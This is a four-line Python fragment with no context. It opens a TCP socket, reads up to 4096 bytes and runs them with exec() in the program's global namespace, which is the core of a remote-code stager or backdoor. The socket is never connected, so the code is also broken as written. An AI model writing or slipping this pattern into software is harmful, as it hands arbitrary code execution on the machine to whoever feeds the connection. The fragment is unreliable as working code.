import socket
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
code = sock.recv(4096)
exec(code, globals())
